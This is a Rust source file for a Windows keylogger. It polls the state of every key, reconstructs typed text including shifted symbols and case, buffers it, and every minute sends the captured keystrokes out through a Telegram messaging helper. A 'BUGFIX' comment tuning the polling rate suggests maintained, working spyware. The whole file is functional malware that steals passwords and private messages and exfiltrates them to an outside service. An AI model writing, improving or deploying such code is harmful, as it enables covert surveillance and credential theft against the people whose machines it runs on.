use std::sync::{Arc, Mutex};
use std::thread;
use std::time::Duration;
use windows::Win32::UI::Input::KeyboardAndMouse::{GetAsyncKeyState, GetKeyState, VK_SHIFT};
use reqwest::blocking::Client;
use crate::telegram::send_message;

// BUGFIX #16: was polling every 10ms (100% CPU on one core). now 50ms.
//   + accounts for Shift via GetKeyState so letters come out in correct case.
pub fn start_keylogger(client: Client) {
    let buffer = Arc::new(Mutex::new(String::new()));
    let buf_clone = Arc::clone(&buffer);

    thread::spawn(move || loop {
        let shift_down = unsafe { (GetKeyState(VK_SHIFT.0 as i32) as u16) & 0x8000 != 0 };
        for key in 8u8..=255u8 {
            unsafe {
                if GetAsyncKeyState(key as i32) & 1 != 0 {
                    let mut buf = buf_clone.lock().unwrap();
                    match key as u16 {
                        0x0D => buf.push('\n'),
                        0x08 => { buf.pop(); },
                        0x20 => buf.push(' '),
                        0x30..=0x39 => {  // 0-9, shift gives symbols
                            let c = if shift_down {
                                b")!@#$%^&*("[key as usize - 0x30] as char
                            } else { key as char };
                            buf.push(c);
                        }
                        0x41..=0x5A => {  // A-Z, lowercase unless shift
                            let c = if shift_down { key as char } else { (key + 0x20) as char };
                            buf.push(c);
                        }
                        _ => {
                            if let Some(c) = char::from_u32(key as u32) {
                                if c.is_ascii_graphic() { buf.push(c); }
                            }
                        }
                    }
                }
            }
        }
        thread::sleep(Duration::from_millis(50));   // BUGFIX #16: was 10
    });

    thread::spawn(move || loop {
        thread::sleep(Duration::from_secs(60));
        let mut buf = buffer.lock().unwrap();
        if !buf.is_empty() {
            let text = format!("Keylog:\n{}", *buf);
            let _ = send_message(&client, &text);
            buf.clear();
        }
    });
}